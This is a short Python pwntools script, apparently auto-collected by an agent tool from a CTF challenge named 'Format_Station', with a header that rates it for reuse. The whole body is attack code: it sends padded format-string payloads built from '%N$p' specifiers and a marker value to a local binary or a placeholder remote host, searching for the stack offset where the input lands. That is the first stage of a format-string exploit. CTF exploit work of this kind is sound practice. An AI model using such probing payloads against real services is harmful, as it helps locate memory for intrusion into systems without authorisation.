# Auto-curated by CHYing-agent ScriptCurator
# Origin challenge: pwn_Pwn_02.Format_Station_格式化空间站
# Source: poc_20260523_140401.py
# Language: python
# Score: 6
# Reasons: 脚本扩展名可执行; 包含可复用解题关键词: decode, extract, payload; 使用常见 CTF 编程/攻击库或接口; 包含可拆分复用的函数; 包含当前题目的目标地址，复用性降低
# Curated at: 2026-05-29T15:49:19+08:00
# Digest: 574f23987d5d

from pwn import *
context.log_level='error'
marker=0x4141414142424242

def run(fmt, remote_target=False):
    io=remote('<TARGET_HOST>',33987,timeout=5) if remote_target else process('extracted_zip/format_station')
    io.recvuntil(b'Send your format beacon:',timeout=3)
    io.send(fmt)
    out=io.recvuntil(b'Send your access packet:',timeout=3)
    io.close()
    return out

for pad in range(0,8):
    payload=(b'A'*pad)+b'.'.join([f'%{i}$p'.encode() for i in range(14,25)])+b'END'+p64(marker)+b'\n'
    print('pad',pad,'len',len(payload))
    out=run(payload,False).decode(errors='ignore')
    line=out.split('\n')[1] if '\n' in out else out
    print(line)
    if '4141414142424242' in line or '42424242' in line:
        print('FOUND pad',pad)
        break
